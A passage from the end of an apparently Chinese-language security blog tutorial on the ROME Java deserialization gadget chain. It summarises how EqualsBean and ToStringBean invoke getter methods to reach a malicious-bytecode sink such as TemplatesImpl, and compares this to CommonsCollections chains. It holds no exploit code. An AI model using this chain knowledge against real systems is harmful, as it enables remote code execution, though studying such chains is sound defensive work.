之后就是加载恶意字节码的流程，不过多赘述

# 总结

用 EqualsBean 的方式去触发链其实不只有 hashset 方法可以作为入口点，以及也不只 templatesImpl 作为最终恶意代码执行的点，它和 ToStringBean 一样，都只是作为攻击链其中的一部分。不过最重要的点还是它两作为 ROME 依赖中组件的特性，就是会调用目标类的 get 方法，这也是存在恶意代码执行的必要条件。
我们学习 ROME 链的时候要和 CommonCollections 链联系起来，虽然 CC 是最开始我们学习 java 反序列化的先导，但其实两者是很像的。分析 ROME 链，我最大的感受可能是对 CC 链等依赖中存在的攻击链新的认识，其实就是分析 java 项目中存在哪些依赖，该依赖有没有漏洞点，能不能作为我最终攻击的跳板。
